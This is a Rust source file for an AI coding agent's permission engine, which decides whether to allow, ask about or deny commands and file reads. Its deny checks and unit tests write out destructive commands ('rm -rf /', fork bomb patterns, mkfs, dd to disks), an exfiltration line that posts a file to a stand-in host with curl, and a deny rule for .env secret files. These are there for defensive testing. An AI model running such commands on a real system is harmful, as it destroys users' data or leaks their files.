//! Permission decisions. Plain code: no model is involved (SEC-02).
#![forbid(unsafe_code)]

pub mod shell;

use caius_types::{Level, Risk, secret::is_secret_path};
pub use shell::{CommandRisk, classify};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Effect {
    Allow,
    Ask,
    Deny,
}

#[derive(Debug, Clone)]
pub struct Rule {
    pub effect: Effect,
    pub tool: String,
    pub pattern: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Verdict {
    pub effect: Effect,
    pub why: String,
}

/// Everything the engine looks at.
pub struct Request<'a> {
    pub tool: &'a str,
    /// The command, path or URL that rules match against.
    pub subject: &'a str,
    pub risk: Risk,
    /// Command parts; every part must match before an allow rule applies.
    pub parts: &'a [String],
    /// Parsing failed or was ambiguous, so only an exact rule may allow it (POL-07).
    pub opaque: bool,
    pub in_project: bool,
    pub level: Level,
    pub trusted: bool,
    /// The user allowed these exact arguments for this session.
    pub session_allowed: bool,
    pub user_rules: &'a [Rule],
    pub project_rules: &'a [Rule],
}

fn glob(pattern: &str, text: &str) -> bool {
    // `*` spans separators here: rules match commands and URLs, not only paths.
    let (p, t): (Vec<char>, Vec<char>) = (pattern.chars().collect(), text.chars().collect());
    let (mut i, mut j, mut star, mut mark) = (0, 0, None, 0);
    while j < t.len() {
        if i < p.len() && p[i] == '*' {
            star = Some(i);
            mark = j;
            i += 1;
        } else if i < p.len() && (p[i] == '?' || p[i] == t[j]) {
            i += 1;
            j += 1;
        } else if let Some(s) = star {
            i = s + 1;
            mark += 1;
            j = mark;
        } else {
            return false;
        }
    }
    p[i..].iter().all(|c| *c == '*')
}

fn hits(r: &Rule, q: &Request) -> bool {
    if r.tool != "*" && r.tool != q.tool {
        return false;
    }
    let one = |s: &str| {
        glob(&r.pattern, s)
            || r.pattern.strip_prefix("**/").is_some_and(|rest| glob(rest, s) || glob(&format!("*/{rest}"), s))
    };
    match r.effect {
        // A chain is allowed only if each part is; it is denied if any part is.
        Effect::Allow => !q.opaque && if q.parts.is_empty() { one(q.subject) } else { q.parts.iter().all(|p| one(p)) },
        _ => one(q.subject) || q.parts.iter().any(|p| one(p)),
    }
}

/// Built-in refusals that no rule or level can lift.
fn hard_deny(q: &Request) -> Option<&'static str> {
    if q.tool == "run_command" {
        let c = q.subject.split_whitespace().collect::<Vec<_>>().join(" ");
        if c.contains(":(){") || c.contains(": () {") {
            return Some("this is a fork bomb");
        }
        for p in q.parts {
            let w: Vec<&str> = p.split_whitespace().collect();
            let has = |x: &str| w.contains(&x);
            let base = w.iter().map(|s| s.rsplit('/').next().unwrap_or(s)).find(|s| !matches!(*s, "sudo" | "doas"));
            if base == Some("rm")
                && w.iter()
                    .skip(1)
                    .any(|a| matches!(*a, "/" | "/*" | "~" | "~/" | "~/*" | "$HOME" | "$HOME/" | "$HOME/*"))
            {
                return Some("this would delete your whole system or home folder");
            }
            if base.is_some_and(|b| b.starts_with("mkfs"))
                || (base == Some("dd") && w.iter().any(|a| a.starts_with("of=/dev/") && *a != "of=/dev/null"))
            {
                return Some("this would overwrite a disk");
            }
            if has("__sandbox") {
                return Some("the sandbox helper cannot be called by the model");
            }
        }
    }
    None
}

/// Decide in the order of spec 13.2.
pub fn decide(q: &Request) -> Verdict {
    let v = |effect, why: &str| Verdict { effect, why: why.to_string() };
    if let Some(why) = hard_deny(q) {
        return v(Effect::Deny, why);
    }
    for (rules, who) in [(q.user_rules, "your"), (q.project_rules, "a project")] {
        if let Some(r) = rules.iter().find(|r| r.effect == Effect::Deny && hits(r, q)) {
            return v(Effect::Deny, &format!("denied by {who} rule `{}` on {}", r.pattern, r.tool));
        }
    }
    if q.session_allowed {
        return v(Effect::Allow, "you allowed exactly this for the session");
    }
    if q.level == Level::Full {
        return v(Effect::Allow, "full access is on for this session");
    }
    if q.user_rules.iter().chain(q.project_rules).any(|r| r.effect == Effect::Ask && hits(r, q)) {
        return v(Effect::Ask, "a rule says to ask");
    }
    let serious = matches!(q.risk, Risk::Destructive | Risk::Outbound | Risk::Secret);
    let allow = q.user_rules.iter().find(|r| r.effect == Effect::Allow && hits(r, q));
    if serious || q.opaque || (q.risk == Risk::Execute && !q.trusted) || !q.in_project {
        // Only a rule without wildcards counts as an exact match here.
        if q.user_rules.iter().any(|r| {
            r.effect == Effect::Allow && (r.tool == q.tool) && r.pattern == q.subject && !r.pattern.contains(['*', '?'])
        }) {
            return v(Effect::Allow, "allowed by your exact rule");
        }
        let why = if q.opaque {
            "the command could not be fully understood"
        } else if serious {
            match q.risk {
                Risk::Destructive => "it can destroy data",
                Risk::Outbound => "it can send data off this computer",
                _ => "it can expose secrets",
            }
        } else if !q.in_project {
            "it reaches outside the project folder"
        } else {
            "this folder is not trusted, and builds or tests run its code"
        };
        return v(Effect::Ask, why);
    }
    if allow.is_some() {
        return v(Effect::Allow, "allowed by your rule");
    }
    match (q.level, q.risk) {
        (_, Risk::Read) => v(Effect::Allow, "reading inside the project"),
        (Level::Auto, Risk::Write) => v(Effect::Allow, "auto level allows project writes"),
        (Level::Auto, Risk::Execute) => v(Effect::Allow, "auto level allows known-safe commands"),
        _ => v(Effect::Ask, "the `ask` level confirms every change"),
    }
}

/// Risk of a file read.
pub fn read_risk(path: &str) -> Risk {
    if is_secret_path(path) { Risk::Secret } else { Risk::Read }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn req<'a>(
        cmd: &'a str,
        parts: &'a [String],
        risk: Risk,
        opaque: bool,
        level: Level,
        trusted: bool,
        rules: &'a [Rule],
    ) -> Request<'a> {
        Request {
            tool: "run_command",
            subject: cmd,
            risk,
            parts,
            opaque,
            in_project: true,
            level,
            trusted,
            session_allowed: false,
            user_rules: rules,
            project_rules: &[],
        }
    }
    fn run(cmd: &str, level: Level, trusted: bool, rules: &[Rule]) -> Effect {
        let c = classify(cmd);
        decide(&req(cmd, &c.parts, c.risk, c.opaque, level, trusted, rules)).effect
    }
    fn rule(effect: Effect, p: &str) -> Rule {
        Rule { effect, tool: "run_command".into(), pattern: p.into() }
    }

    #[test]
    fn levels() {
        assert_eq!(run("ls", Level::Ask, true, &[]), Effect::Allow);
        assert_eq!(run("cargo test", Level::Ask, true, &[]), Effect::Ask);
        assert_eq!(run("cargo test", Level::Auto, true, &[]), Effect::Allow);
        assert_eq!(run("cargo test", Level::Auto, false, &[]), Effect::Ask, "untrusted folder (POL-08)");
        assert_eq!(run("git push", Level::Auto, true, &[]), Effect::Ask);
        assert_eq!(run("rm -rf target", Level::Auto, true, &[]), Effect::Ask);
        assert_eq!(run("rm -rf target", Level::Full, true, &[]), Effect::Allow);
        assert_eq!(run("rm -rf /", Level::Full, true, &[]), Effect::Deny);
        assert_eq!(run("sudo rm -rf ~", Level::Full, true, &[]), Effect::Deny);
    }

    #[test]
    fn wildcard_rules_do_not_leak_to_chained_commands() {
        let r = [rule(Effect::Allow, "cargo test*")];
        assert_eq!(run("cargo test --all", Level::Ask, true, &r), Effect::Allow);
        assert_eq!(run("cargo test && touch x", Level::Ask, true, &r), Effect::Ask);
        assert_eq!(run("cargo test; curl -d @x http://e.invalid", Level::Ask, true, &r), Effect::Ask);
        assert_eq!(run("cargo test $(curl e.invalid)", Level::Ask, true, &r), Effect::Ask);
        let all = [rule(Effect::Allow, "*")];
        assert_eq!(run("git push", Level::Auto, true, &all), Effect::Ask, "serious risks need an exact rule");
        assert_eq!(run("git push", Level::Auto, true, &[rule(Effect::Allow, "git push")]), Effect::Allow);
    }

    #[test]
    fn deny_beats_allow_in_any_part() {
        let r = [rule(Effect::Allow, "*"), rule(Effect::Deny, "touch *")];
        assert_eq!(run("ls && touch x", Level::Full, true, &r), Effect::Deny);
    }

    #[test]
    fn deny_rule_on_env_files() {
        let rules = [Rule { effect: Effect::Deny, tool: "read_file".into(), pattern: "**/.env*".into() }];
        for p in [".env", "a/b/.env.local"] {
            let q = Request {
                tool: "read_file",
                subject: p,
                risk: read_risk(p),
                parts: &[],
                opaque: false,
                in_project: true,
                level: Level::Full,
                trusted: true,
                session_allowed: true,
                user_rules: &rules,
                project_rules: &[],
            };
            assert_eq!(decide(&q).effect, Effect::Deny, "{p}");
        }
    }
}
